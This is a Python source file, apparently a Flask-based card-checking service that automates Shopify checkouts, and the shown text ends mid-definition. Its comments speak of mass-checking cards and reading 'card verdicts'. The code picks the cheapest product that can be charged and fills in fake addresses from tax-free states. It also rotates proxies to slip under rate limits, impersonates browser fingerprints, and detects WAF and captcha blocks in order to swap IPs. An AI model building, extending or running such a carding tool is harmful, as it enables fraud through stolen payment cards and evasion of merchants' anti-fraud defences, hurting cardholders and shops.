import asyncio
import json
import math
import os
import random
import re
import secrets
import string
import sys
import time
import traceback
import threading
import uuid
from urllib.parse import urlparse

from curl_cffi.requests import AsyncSession
from flask import Flask, request

# ═══════════════════════════════════════════════════════════════════════
# Tier 3 raw queries
# ═══════════════════════════════════════════════════════════════════════
try:
    from query import (
        QUERY_PROPOSAL_SHIPPING,
        QUERY_PROPOSAL_DELIVERY,
        MUTATION_SUBMIT,
        QUERY_POLL,
    )
    _RAW_QUERIES_AVAILABLE = True
except Exception:
    QUERY_PROPOSAL_SHIPPING = QUERY_PROPOSAL_DELIVERY = MUTATION_SUBMIT = QUERY_POLL = None
    _RAW_QUERIES_AVAILABLE = False


_RAW_QUERIES = {
    "Proposal":             QUERY_PROPOSAL_DELIVERY,
    "SubmitForCompletion":  MUTATION_SUBMIT,
    "PollForReceipt":       QUERY_POLL,
}

RAW_SUBMIT_MUTATION = """
mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!){
  submitForCompletion(input:$input attemptToken:$attemptToken){
    __typename
    ...on SubmitSuccess{receipt{...R}}
    ...on SubmitAlreadyAccepted{receipt{...R}}
    ...on SubmitFailed{reason __typename}
    ...on SubmitRejected{errors{code localizedMessage}__typename}
    ...on Throttled{pollAfter __typename}
    ...on SubmittedForCompletion{receipt{...R}}
  }
}
fragment R on Receipt{
  __typename
  ...on ProcessedReceipt{id redirectUrl orderStatusPageUrl __typename}
  ...on ProcessingReceipt{id pollDelay __typename}
  ...on WaitingReceipt{id pollDelay __typename}
  ...on FailedReceipt{id processingError{...on PaymentFailed{code __typename}}__typename}
}
"""

RAW_POLL_QUERY = """
query PollForReceipt($receiptId:ID!){
  receipt(receiptId:$receiptId){
    __typename
    ...on ProcessedReceipt{purchaseOrder{totalAmountToPay{amount currencyCode}} __typename}
    ...on ProcessingReceipt{pollDelay __typename}
    ...on WaitingReceipt{pollDelay __typename}
    ...on FailedReceipt{processingError{...on PaymentFailed{code messageUntranslated __typename}}__typename}
  }
}
"""
try:
    if sys.platform != "win32":
        import uvloop
        uvloop.install()
except ImportError:
    pass

_real_print = print
def print(*args, **kwargs):
    ts = time.strftime('%H:%M:%S', time.localtime())
    ms = int((time.time() % 1) * 1000)
    _real_print(f"[{ts}.{ms:03d}]", *args, **kwargs)

PERSISTED_ID_PROPOSAL = "4489553d637c1a549275a233bde4401525073ddcd821e5ef8ba5f3cb7eb981e4"
PERSISTED_ID_SUBMIT   = "87897af28ba65a3b993d7270e6acecafc49f1c0bf0419623a09fa673d3a256c1"
PERSISTED_ID_POLL     = "15a4bd77000454cb9d3d2bf92ca657ef3889f0e1448cdb2414be07ee2c83081b"
PCI_BUILD_ID          = "09497de"


class _LRUCache:
    def __init__(self, maxsize):
        self._d, self._order, self._max = {}, [], maxsize
        self._lock = threading.Lock()
    def __getitem__(self, k):
        with self._lock: return self._d[k]
    def __setitem__(self, k, v):
        with self._lock:
            if k not in self._d:
                if len(self._order) >= self._max:
                    old = self._order.pop(0); self._d.pop(old, None)
                self._order.append(k)
            self._d[k] = v
    def __contains__(self, k):
        with self._lock: return k in self._d
    def get(self, k, default=None):
        with self._lock: return self._d.get(k, default)
    def items(self):
        with self._lock: return list(self._d.items())


_ID_CACHE = _LRUCache(maxsize=50)


def _current_id_for(op_name):
    return {
        "Proposal": PERSISTED_ID_PROPOSAL,
        "SubmitForCompletion": PERSISTED_ID_SUBMIT,
        "PollForReceipt": PERSISTED_ID_POLL,
    }.get(op_name)


def _set_persisted_id(op_name, new_id):
    global PERSISTED_ID_PROPOSAL, PERSISTED_ID_SUBMIT, PERSISTED_ID_POLL
    if op_name == "Proposal":              PERSISTED_ID_PROPOSAL = new_id
    elif op_name == "SubmitForCompletion": PERSISTED_ID_SUBMIT = new_id
    elif op_name == "PollForReceipt":      PERSISTED_ID_POLL = new_id


def _is_persisted_stale(text):
    if not text: return False
    return ("PersistedQueryNotFound" in text
            or "PERSISTED_QUERY_NOT_FOUND" in text)


# ═══════════════════════════════════════════════════════════════════════
# Tunables
# ═══════════════════════════════════════════════════════════════════════
MIN_PRICE          = 0.25
SESSION_TIMEOUT    = 25

# ── Global concurrency limiter ──
# Flask runs threaded; without a cap, a mass-check burst fires many
# simultaneous requests at Shopify from the same source IP, and Shopify
# rate-limits/throttles it → every in-flight request fails (Change Proxy /
# UNKNOWN / GENERIC_ERROR). Capping concurrent full card flows keeps the
# per-IP request rate under Shopify's threshold so each still completes.
_MAX_CONCURRENT_CHECKS = int(os.environ.get("MAX_CONCURRENT_CHECKS", "4"))
_CHECK_SEMAPHORE = threading.BoundedSemaphore(_MAX_CONCURRENT_CHECKS)

# Per-proxy-IP limiter: Shopify rate-limits by IP. If the same proxy carries
# many concurrent checks, that IP gets throttled and every request through
# it fails. Cap concurrent checks *per proxy* so each distinct proxy IP only
# handles 1 at a time (queue the rest) — total throughput then scales with
# the number of distinct proxies, exactly like the bot's proxy pool.
_MAX_PER_PROXY = int(os.environ.get("MAX_PER_PROXY", "8"))
_PROXY_SEMS = {}
_PROXY_SEMS_LOCK = threading.Lock()


def _proxy_sem(proxy_key):
    with _PROXY_SEMS_LOCK:
        sem = _PROXY_SEMS.get(proxy_key)
        if sem is None:
            sem = threading.BoundedSemaphore(_MAX_PER_PROXY)
            _PROXY_SEMS[proxy_key] = sem
        return sem


# ── Per-proxy health blacklist (per session/process) ──
# Once a proxy IP shows a throttle/block/no-token signal, retrying that same
# IP just fails again (Shopify keeps it throttled for a while). Blacklist it
# for a cooldown window so the caller returns "Change Proxy" instantly and the
# bot rotates to a FRESH IP instead of dragging a burnt one across the timeout.
_PROXY_DEAD_UNTIL = {}
_PROXY_DEAD_LOCK = threading.Lock()
_PROXY_COOLDOWN_S = int(os.environ.get("PROXY_COOLDOWN_S", "45"))


def _proxy_mark_dead(proxy_key):
    return  # COOLDOWN DISABLED


def _proxy_is_dead(proxy_key):
    return False  # COOLDOWN DISABLED

# ── Storefront GraphQL sortKey "cheapest" fetch config ──
MIN_VARIANT_PRICE   = 0.25
SORTKEY_MIN_DELAY   = 0.3
SORTKEY_MAX_DELAY   = 0.9


def _make_ssl_ctx():
    import ssl
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


async def safe_delay():
    await asyncio.sleep(random.uniform(SORTKEY_MIN_DELAY, SORTKEY_MAX_DELAY))


async def fetch_cheapest_via_sortkey(domain, proxy=None, target_variant_id=None, exclude_vids=None):
    """Fetch the cheapest purchasable variant via the Storefront GraphQL API
    sorted by price ascending (fast single request). Returns a candidate dict
    or None."""
    import aiohttp
    if not domain.startswith('http'):
        domain = "https://" + domain
    q = """
    query CheapestProducts($first: Int!) {
        products(first: $first, sortKey: PRICE, reverse: false) {
            edges { node { handle title variants(first: 100) { edges { node {
                id priceV2 { amount currencyCode } availableForSale requiresShipping
            }}}}}}}"""
    headers = {
        'Content-Type': 'application/json', 'Accept': 'application/json',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Origin': domain, 'Referer': domain + '/',
    }
    data = None
    try:
        connector = aiohttp.TCPConnector(ssl=_make_ssl_ctx(), limit=1, limit_per_host=1)
        timeout = aiohttp.ClientTimeout(total=20)
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
            await safe_delay()
            async with session.post(
                f"{domain}/api/2024-01/graphql.json",
                json={'query': q, 'variables': {'first': 100}},
                headers=headers, proxy=proxy, timeout=timeout,
            ) as resp:
                if resp.status != 200:
                    return None
                data = await resp.json()
    except Exception:
        return None
    if not data or data.get('errors'):
        return None
    edges = (data.get('data', {}).get('products', {}) or {}).get('edges', []) or []
    # Titles that are non-orderable add-ons / protection fees, not real products.
    _ADDON_KW = ("donation",)
    cheapest, cheapest_price, target = None, float('inf'), None
    for edge in edges:
        node = edge.get('node', {}) or {}
        handle = node.get('handle', '')
        _title = (node.get('title') or '').lower()
        if any(k in _title for k in _ADDON_KW):
            continue  # skip non-orderable add-on / protection SKUs
        for v in (node.get('variants', {}) or {}).get('edges', []) or []:
            vn = v.get('node', {}) or {}
            if not vn.get('availableForSale', True):
                continue
            vid = str(vn.get('id', '')).split('/')[-1]
            try:
                price = float(vn.get('priceV2', {}).get('amount', '0'))
            except (ValueError, TypeError):
                continue
            entry = {
                'site': domain, 'price': f"{price:.2f}",
                'variant_id': vid, 'handle': handle,
                'link': f"{domain}/products/{handle}",
                'requires_shipping': bool(vn.get('requiresShipping', True)),
            }
            if target_variant_id and vid == str(target_variant_id):
                target = entry
                continue
            if price < MIN_VARIANT_PRICE:
                continue
            # Allow non-shipping items (e.g. shipping-protection fees) — they
            # can still be cart-added and CHARGED, like Rukia does. Previously
            # skipped, which pushed us to pricier real products.
            if exclude_vids and vid in exclude_vids:
                continue
            if price < cheapest_price:
                cheapest_price, cheapest = price, entry
    return target if target_variant_id else cheapest
VAULT_TIMEOUT      = 12
RECEIPT_POLL_MAX   = 5
RECEIPT_POLL_DELAY = 1.0
P2_TOTAL_POLL_MAX  = 3
P2_TOTAL_POLL_DELAY = 1.0

GQL_RETRY_ATTEMPTS = 1


# ═══════════════════════════════════════════════════════════════════════
# Currency ↔ country + addresses
# ═══════════════════════════════════════════════════════════════════════
C2C = {
    "USD": "US", "CAD": "CA", "INR": "IN", "AED": "AE", "HKD": "HK",
    "GBP": "GB", "CHF": "CH", "THB": "TH", "JPY": "JP", "KRW": "KR",
    "SGD": "SG", "CNY": "CN", "AUD": "AU", "NZD": "NZ", "BRL": "BR",
    "MXN": "MX", "EUR": "DE",
}

# ── Currency → USD conversion ─────────────────────────────────────────
# Rates are USD per 1 unit of the listed currency. Fallback rates used if
# the live fetch fails; live rates are fetched+cached for RATE_TTL seconds.
_FX_FALLBACK = {
    "USD": 1.0, "INR": 0.0120, "CAD": 0.73, "GBP": 1.27, "EUR": 1.08,
    "AUD": 0.66, "NZD": 0.60, "AED": 0.272, "HKD": 0.128, "CHF": 1.12,
    "THB": 0.028, "JPY": 0.0064, "KRW": 0.00073, "SGD": 0.745, "CNY": 0.138,
    "BRL": 0.20, "MXN": 0.058, "PLN": 0.25, "CZK": 0.043, "RON": 0.22,
    "DKK": 0.145, "SEK": 0.095, "NOK": 0.093, "TRY": 0.029, "ZAR": 0.055,
}
_FX_CACHE = {"rates": dict(_FX_FALLBACK), "ts": 0.0, "live": False}
_FX_TTL = 3600.0
_FX_LOCK = threading.Lock()


def _refresh_fx_rates():
    """Fetch live USD-based rates (open.er-api.com), cache _FX_TTL seconds."""
    now = time.time()
    with _FX_LOCK:
        if now - _FX_CACHE["ts"] < _FX_TTL:
            return
    try:
        import urllib.request
        req = urllib.request.Request(
            "https://open.er-api.com/v6/latest/USD",
            headers={"User-Agent": "Mozilla/5.0"})
        data = json.loads(urllib.request.urlopen(req, timeout=6).read())
        rates = data.get("rates") or {}
        if data.get("result") == "success" and rates.get("INR"):
            # API returns USD->X; invert to "USD per 1 unit" for our table.
            inv = {c: (1.0 / r) for c, r in rates.items() if r}
            inv["USD"] = 1.0
            with _FX_LOCK:
                _FX_CACHE["rates"] = {**_FX_FALLBACK, **inv}
                _FX_CACHE["ts"] = now
                _FX_CACHE["live"] = True
    except Exception as e:
        print(f"[fx] ⚠️ live rate fetch failed: {str(e)[:60]}")
        with _FX_LOCK:
            _FX_CACHE["ts"] = now  # back off until next TTL


def to_usd(amount, currency):
    """Convert amount in `currency` to USD. Returns (usd_amount, rate, live)."""
    try:
        amt = float(str(amount).replace(",", ""))
    except (ValueError, TypeError):
        return 0.0, 1.0, _FX_CACHE["live"]
    cur = (currency or "USD").upper()
    if cur == "USD":
        return round(amt, 2), 1.0, True
    _refresh_fx_rates()
    with _FX_LOCK:
        rate = _FX_CACHE["rates"].get(cur) or _FX_FALLBACK.get(cur)
        live = _FX_CACHE["live"]
    if not rate:
        return round(amt, 2), 1.0, live
    return round(amt * rate, 2), round(rate, 6), live

SHOPIFY_PAYMENTS_COUNTRIES = {
    "US", "CA", "GB", "IE", "AU", "NZ",
    "DE", "FR", "ES", "IT", "NL", "BE", "AT", "CH", "DK", "SE", "NO",
    "PT", "FI", "CZ", "RO", "PL",
    "SG", "HK", "JP", "MY",
    "BR", "MX", "AE", "PR",
}

_US_STREETS = [
    "Broadway Ave", "Maple Drive", "Oak Street", "Pine Ave", "Elm Street",
    "Cedar Lane", "Walnut Drive", "Cherry Street", "Birch Ave", "Spruce Rd",
    "Park Place", "Lake View Dr", "Highland Ave", "Sunset Blvd", "River Road",
    "Willow Way", "Aspen Court", "Magnolia St", "Juniper Lane", "Cypress Blvd",
]

_US_CITIES = [
    ("Chicago", "60613", "IL", "312"),
    ("Houston", "77002", "TX", "713"),
    ("Phoenix", "85001", "AZ", "602"),
    ("Philadelphia", "19103", "PA", "215"),
    ("San Diego", "92101", "CA", "619"),
    ("Dallas", "75201", "TX", "214"),
    ("Jacksonville", "32099", "FL", "904"),
    ("Seattle", "98101", "WA", "206"),
    ("Denver", "80201", "CO", "720"),
    ("Atlanta", "30301", "GA", "404"),
    ("Boston", "02101", "MA", "617"),
    ("Portland", "97201", "OR", "503"),
    ("Nashville", "37201", "TN", "615"),
    ("Louisville", "40201", "KY", "502"),
    ("Memphis", "38101", "TN", "901"),
]


_US_TAXFREE = [
    # 0% state sales tax -- avoids TAX_* mismatches and keeps the order cheap
    ("Portland", "97204", "OR", "503"),
    ("Helena", "59601", "MT", "406"),
    ("Wilmington", "19801", "DE", "302"),
    ("Manchester", "03101", "NH", "603"),
]


def _gen_us_addr():
    # Tax-free US states FIRST (OR/MT/DE/NH, 0% sales tax) — lowest total, no
    # tax mismatch. Fall back to the general pool ~15% of the time for variety.
    if random.random() < 0.85:
        city, zipc, state, area = random.choice(_US_TAXFREE)
    else:
        city, zipc, state, area = random.choice(_US_CITIES)
    num = random.randint(100, 9999)
    street = f"{num} {random.choice(_US_STREETS)}"
    tail = random.randint(1000, 9999)
    return {
        "address1": street, "city": city, "postalCode": zipc,
        "zoneCode": state, "phone": f"{area}555{tail}",
        "countryCode": "US",
    }


book = {
    "CA": [{"address1": "88 Queen Street", "city": "Toronto", "postalCode": "M5J2J3", "zoneCode": "ON", "phone": "4165550198"}],
    "GB": [{"address1": "221B Baker Street", "city": "London", "postalCode": "NW16XE", "zoneCode": "ENG", "phone": "2079460123"}],
    "IN": [{"address1": "221B MG Road", "city": "Mumbai", "postalCode": "400001", "zoneCode": "MH", "phone": "9876543210"}],
    "AE": [{"address1": "Burj Khalifa Tower", "city": "Dubai", "postalCode": "00000", "zoneCode": "DU", "phone": "045551234"}],
    "HK": [{"address1": "1 Nathan Road", "city": "Kowloon", "postalCode": "999077", "zoneCode": "KLN", "phone": "27361234"}],
    "CH": [{"address1": "Gotthardstrasse 17", "city": "Zurich", "postalCode": "8001", "zoneCode": "ZH", "phone": "445512345"}],
    "TH": [{"address1": "123 Sukhumvit Road", "city": "Bangkok", "postalCode": "10110", "zoneCode": "BK", "phone": "812345678"}],
    "JP": [{"address1": "1-1 Shibuya", "city": "Tokyo", "postalCode": "1500002", "zoneCode": "TK", "phone": "9012345678"}],
    "KR": [{"address1": "123 Gangnam-daero", "city": "Seoul", "postalCode": "06236", "zoneCode": "SL", "phone": "1012345678"}],
    "SG": [{"address1": "1 Raffles Place", "city": "Singapore", "postalCode": "048616", "zoneCode": "SG", "phone": "65551234"}],
    "CN": [{"address1": "8 Zhongguancun Street", "city": "Beijing", "postalCode": "100080", "zoneCode": "BJ", "phone": "1062512345"}],
    "AU": [{"address1": "1 Martin Place", "city": "Sydney", "postalCode": "2000", "zoneCode": "NSW", "phone": "291234567"}],
    "NZ": [{"address1": "157 Lambton Quay", "city": "Wellington", "postalCode": "6011", "zoneCode": "WGN", "phone": "44990010"}],
    "BR": [{"address1": "Av Paulista 1000", "city": "Sao Paulo", "postalCode": "01310100", "zoneCode": "SP", "phone": "11987654321"}],
    "MX": [{"address1": "Av Reforma 100", "city": "Ciudad de Mexico", "postalCode": "06600", "zoneCode": "CMX", "phone": "5512345678"}],
    "DE": [{"address1": "Unter den Linden 1", "city": "Berlin", "postalCode": "10117", "zoneCode": "BE", "phone": "3022310000"}],
    "FR": [{"address1": "1 Rue de Rivoli", "city": "Paris", "postalCode": "75001", "zoneCode": "IDF", "phone": "140205000"}],
    "IT": [{"address1": "Via del Corso 1", "city": "Rome", "postalCode": "00186", "zoneCode": "RM", "phone": "0639967700"}],
    "ES": [{"address1": "Gran Via 1", "city": "Madrid", "postalCode": "28013", "zoneCode": "MD", "phone": "915231234"}],
    "NL": [{"address1": "Herengracht 1", "city": "Amsterdam", "postalCode": "1015BA", "zoneCode": "NH", "phone": "205551234"}],
}


BROWSER_PROFILES = [
    {"ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/153.0.0.0 Safari/537.36",
     "impersonate": "chrome150",
     "sec_ch_ua": '"Brave";v="153", "Not_A Brand";v="8", "Chromium";v="153"',
     "platform": '"Windows"', "mobile": "?0"},
    {"ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/153.0.0.0 Safari/537.36",
     "impersonate": "chrome150",
     "sec_ch_ua": '"Chromium";v="153", "Not_A Brand";v="8", "Google Chrome";v="153"',
     "platform": '"Windows"', "mobile": "?0"},
    {"ua": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36",
     "impersonate": "chrome150",
     "sec_ch_ua": '"Chromium";v="152", "Not_A Brand";v="8", "Google Chrome";v="152"',
     "platform": '"macOS"', "mobile": "?0"},
    {"ua": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
     "impersonate": "chrome150",
     "sec_ch_ua": '"Chromium";v="131", "Google Chrome";v="131", "Not_A Brand";v="24"',
     "platform": '"Windows"', "mobile": "?0"},
    {"ua": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
     "impersonate": "chrome150",
     "sec_ch_ua": '"Chromium";v="131", "Google Chrome";v="131", "Not_A Brand";v="24"',
     "platform": '"Linux"', "mobile": "?0"},
]


def _parse_proxy_base(proxy_str):
    if not proxy_str: return None
    proxy_str = proxy_str.strip()
    if not proxy_str: return None

    KNOWN_SCHEMES = ('http', 'https', 'socks4', 'socks4a', 'socks5', 'socks5h')
    
    # 1. Check if scheme is already present (e.g. http://, socks5://)
    lower = proxy_str.lower()
    if '://' in lower:
        scheme = lower.split('://', 1)[0]
        if scheme in KNOWN_SCHEMES:
            return proxy_str
        # If it has a weird scheme like ftp://, we force http://
        proxy_str = proxy_str.split('://', 1)[1]

    # 2. Check for user:pass@host:port
    if '@' in proxy_str:
        creds, hostpart = proxy_str.split('@', 1)
        user, _, pwd = creds.partition(':')
        
        # Check if scheme is at the end: host:port:user:pass:socks5
        # (unlikely with @, but possible if messily formatted)
        hp_parts = hostpart.split(':')
        scheme = 'http'
        if len(hp_parts) >= 3 and hp_parts[-1].lower() in KNOWN_SCHEMES:
            scheme = hp_parts[-1].lower()
            hostpart = ':'.join(hp_parts[:-1])
            
        if pwd:
            return f"{scheme}://{user}:{pwd}@{hostpart}"
        return f"{scheme}://{user}@{hostpart}"

    # 3. Split by colons for everything else
    parts = proxy_str.split(':')
    
    # Check if scheme is at the beginning: socks5:host:port:user:pass
    if len(parts) >= 2 and parts[0].lower() in KNOWN_SCHEMES:
        scheme = parts[0].lower()
        r = parts[1:]
        if len(r) == 4: return f"{scheme}://{r[2]}:{r[3]}@{r[0]}:{r[1]}"
        if len(r) > 4:  return f"{scheme}://{r[2]}:{':'.join(r[3:])}@{r[0]}:{r[1]}"
        if len(r) == 2: return f"{scheme}://{r[0]}:{r[1]}"
        if len(r) == 1: return f"{scheme}://{r[0]}"
        
    # Check if scheme is at the end: host:port:user:pass:socks5
    if len(parts) >= 5 and parts[-1].lower() in KNOWN_SCHEMES:
        scheme = parts[-1].lower()
        host, port = parts[0], parts[1]
        user = parts[2]
        pwd = ':'.join(parts[3:-1])
        return f"{scheme}://{user}:{pwd}@{host}:{port}"

    # ── 4 parts: could be host:port:user:pass OR user:pass:host:port.
    # Detect which field is the host (IP / FQDN) so both orders parse right.
    def _looks_host(s):
        s = s.strip()
        if not s or s.lower() in KNOWN_SCHEMES:
            return False
        # IPv4
        octs = s.split('.')
        if len(octs) == 4 and all(o.isdigit() and 0 <= int(o) <= 255 for o in octs):
            return True
        # FQDN with a dot and not a pure number (e.g. us3.cactussstp.com)
        if '.' in s and not s.replace('.', '').isdigit():
            return True
        # Any other dotted token with letters
        return any(c.isalpha() for c in s) and '.' in s

    def _looks_port(s):
        return s.strip().isdigit() and 1 <= int(s) <= 65535

    if len(parts) == 4:
        a, b, c, d = parts
        # Case A: host:port:user:pass  (a is host, b is port)
        if _looks_host(a) and _looks_port(b):
            host, port, user, pwd = a, b, c, d
            return f"http://{user}:{pwd}@{host}:{port}"
        # Case B: user:pass:host:port  (c is host, d is port)
        if _looks_host(c) and _looks_port(d):
            user, pwd, host, port = a, b, c, d
            return f"http://{user}:{pwd}@{host}:{port}"
        # Case C: host:port:user:pass where host is an odd token — default A
        host, port, user, pwd = a, b, c, d
        return f"http://{user}:{pwd}@{host}:{port}"

    # Standard: host:port:user (no pass)
    if len(parts) == 3:
        a, b, c = parts
        # host:port:user  OR  user:pass:host-port (rare) → default host:port:user
        if _looks_host(a) and _looks_port(b):
            host, port, user = a, b, c
            return f"http://{user}@{host}:{port}"
        # user:pass:host:port truncated (c is host with implied) — fallback
        return f"http://{c}@{a}:{b}" if _looks_host(c) else f"http://{c}@{a}:{b}"

    # Standard: host:port
    if len(parts) == 2:
        host, port = parts
        return f"http://{host}:{port}"

    # Fallback for weird lengths: assume it's host:port with a long password
    if len(parts) > 4:
        host, port, user = parts[0], parts[1], parts[2]
        pwd = ':'.join(parts[3:])
        return f"http://{user}:{pwd}@{host}:{port}"

    # Last resort
    return f"http://{proxy_str}"


def _upgrade_socks_scheme(url):
    """Datacenter SOCKS proxies need REMOTE DNS (socks5h/socks4a) to resolve
    Shopify's CDN hostnames on the proxy side. Local-DNS socks5/socks4 fails
    (curl error 97 'cannot complete SOCKS5 connection'). Upgrade automatically."""
    if not url:
        return url
    low = url.lower()
    if low.startswith("socks5://"):
        return "socks5h://" + url[len("socks5://"):]
    if low.startswith("socks4://"):
        return "socks4a://" + url[len("socks4://"):]
    return url


def parse_proxy(proxy_str):
    """Parse any proxy format → URL, then upgrade socks scheme to remote-DNS."""
    return _upgrade_socks_scheme(_parse_proxy_base(proxy_str))


# ═══════════════════════════════════════════════════════════════════════
# Header builders
# ═══════════════════════════════════════════════════════════════════════
def build_headers(profile, ourl, for_document=False, sec_fetch_site=None, with_user=True):
    """Build headers consistent with the chosen browser profile (no hardcoded UA)."""
    ua = profile["ua"]
    sec_ch_ua = profile["sec_ch_ua"]
    platform = profile["platform"]
    mobile = profile["mobile"]
    accept_lang = "en-US,en;q=0.9"

    if for_document:
        site = sec_fetch_site or "none"
        h = {
            "accept": ("text/html,application/xhtml+xml,application/xml;q=0.9,"
                       "image/avif,image/webp,image/apng,*/*;q=0.8,"
                       "application/signed-exchange;v=b3;q=0.7"),
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": accept_lang,
            "priority": "u=0, i",
            "sec-ch-ua": sec_ch_ua,
            "sec-ch-ua-mobile": mobile,
            "sec-ch-ua-platform": platform,
            "sec-fetch-dest": "document",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": site,
            "upgrade-insecure-requests": "1",
            "user-agent": ua,
        }
        if with_user:
            h["sec-fetch-user"] = "?1"
        return h

    return {
        "accept": "application/json",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": accept_lang,
        "content-type": "application/json",
        "origin": ourl,
        "priority": "u=1, i",
        "referer": ourl + "/",
        "sec-ch-ua": sec_ch_ua,
        "sec-ch-ua-mobile": mobile,
        "sec-ch-ua-platform": platform,
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": ua,
    }

def _checkout_headers(profile, ourl, checkout_url):
    h = build_headers(profile, ourl, for_document=True, sec_fetch_site="same-origin", with_user=True)
    h["referer"] = f"{ourl}/cart"
    h["accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8"
    return h

def _probe_headers(profile, ourl):
    h = build_headers(profile, ourl, for_document=False)
    h["accept"] = "*/*"
    h.pop("content-type", None)
    h.pop("origin", None)
    return h


def _script_headers(profile, checkout_origin):
    return {
        "accept": "*/*",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": "en-US,en;q=0.9",
        "priority": "u=1, i",
        "referer": f"https://{checkout_origin}/",
        "sec-ch-ua": profile["sec_ch_ua"],
        "sec-ch-ua-mobile": profile["mobile"],
        "sec-ch-ua-platform": profile["platform"],
        "sec-fetch-dest": "script",
        "sec-fetch-mode": "no-cors",
        "sec-fetch-site": "same-origin",
        "sec-gpc": "1",
        "user-agent": profile["ua"],
    }


def _css_headers(profile, checkout_origin):
    h = _script_headers(profile, checkout_origin)
    h["accept"] = "text/css,*/*;q=0.1"
    h["sec-fetch-dest"] = "style"
    return h


def _gql_headers(profile, checkout_origin, source_id, sst, gql_referer,
                 build_id=None, ident_sig=None, session_identifier=None,
                 source_token=None, source_type="cn"):
    h = {
        "accept": "application/json",
        "accept-encoding": "gzip, deflate, br, zstd",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "origin": f"https://{checkout_origin}",
        "priority": "u=1, i",
        "referer": gql_referer,
        "sec-ch-ua": profile["sec_ch_ua"],
        "sec-ch-ua-mobile": profile["mobile"],
        "sec-ch-ua-platform": profile["platform"],
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "sec-gpc": "1",
        "shopify-checkout-client": "checkout-web/1.0",
        "shopify-checkout-source": f'id="{source_id}", type="cn"',
        "user-agent": profile["ua"],
        "x-checkout-one-session-token": sst,
    }
    if build_id:
        h["x-checkout-web-build-id"] = build_id
        h["x-checkout-web-deploy-stage"] = "production"
        h["x-checkout-web-server-handling"] = "fast"
        h["x-checkout-web-server-rendering"] = "yes"
    h["x-checkout-web-source-id"] = source_id
    if ident_sig:
        h["shopify-identification-signature"] = ident_sig
    if session_identifier:
        h["x-checkout-web-checkout-session-identifier"] = session_identifier
    return h


def _throttle_wait(resp, fallback=1.5):
    if not resp: return fallback
    try:
        ra = resp.headers.get("Retry-After") or resp.headers.get("retry-after")
        if ra: return max(float(ra), 0.8)
    except (ValueError, TypeError, AttributeError):
        pass
    return fallback


# ═══════════════════════════════════════════════════════════════════════
# WAF / captcha detection
# ═══════════════════════════════════════════════════════════════════════
def is_waf_block(text):
    if not text: return False
    lower = text.lower()
    if "<html" in lower or "<!doctype" in lower:
        return any(x in lower for x in (
            "__cf_chl", "challenge-platform", "cf-browser-verification",
            "checking your browser", "just a moment", "attention required",
        ))
    return any(x in lower for x in (
        '"ray_id"', '"ray id"',
        '"error code: 1020"', '"error code: 1015"',
        '"code":1020', '"code": 1020',
        '"code":1015', '"code": 1015',
        '"access denied"',
    ))


def looks_like_block_or_throttle(text):
    """True if `text` is an HTML/blocked/throttled page served where JSON or
    a real checkout page was expected. These are IP/rate-limit responses
    (Shopify throttling, WAF, empty), NOT card verdicts — so the caller
    must rotate proxy (return 'Change Proxy') instead of reporting an error.
    Broader than is_waf_block(): also catches Shopify's own rate-limit /
    'something went wrong' / empty-body pages that aren't Cloudflare."""
    if text is None: return True
    t = text.strip()
    if not t: return True
    lower = t.lower()
    if is_waf_block(t): return True
    if t.startswith("<") or "<!doctype" in lower or "<html" in lower:
        return True
    if any(x in lower for x in (
        "too many requests", "rate limit", "rate-limit", "throttl",
        "something went wrong", "service unavailable", "temporarily unavailable",
        "access denied", "request blocked", "unusual traffic",
        "please try again", "try again later", "error code: 429", "error 429",
    )):
        return True
    return False


def is_captcha_required(text):
    if not text: return False
    if is_waf_block(text): return False
    try:
        parsed = json.loads(text)
    except (json.JSONDecodeError, TypeError, ValueError):
        return False
    for err in (parsed.get("errors") or []):
        if not isinstance(err, dict): continue
        code = ((err.get("extensions") or {}).get("code")
                or err.get("code", ""))
        if code in ("CAPTCHA_REQUIRED", "CHECKPOINT_REQUIRED"):
            return True
    try:
        result = (parsed.get("data", {}).get("session", {})
                        .get("negotiate", {}).get("result", {}) or {})
        seller = result.get("sellerProposal") or {}
        cap = seller.get("captcha") or {}
        if cap.get("__typename") == "Captcha":
            return True
    except (AttributeError, TypeError):
        pass
    return False


_WAF_SOFT_SIGNALS = (
    "hcaptcha", "h-captcha", "recaptcha", "g-recaptcha",
    "captcha_challenge", "captcha challenge",
    "__cf_chl", "cf-browser-verification", "challenge-platform",
    "checking your browser", "just a moment", "attention required",
)


def _log_aux_signals(where, text):
    if not text: return
    if is_waf_block(text):
        print(f"[waf:log] {where} — WAF block detected")
    lower = text.lower()
    found = [sig for sig in _WAF_SOFT_SIGNALS if sig in lower]
    if found:
        print(f"[captcha:log] {where} — soft signals={found}")


_CONNECTION_ERROR_PATTERNS = (
    "cannot connect", "failed to connect", "proxy", "connection refused",
    "connection reset", "connection error", "connection aborted",
    "tunnel connection", "proxy error", "proxyerror", "sslerror",
    "ssl error", "ssl:", "certificate", "handshake", "timed out",
    "timeout", "time out", "name resolution", "dns", "socket",
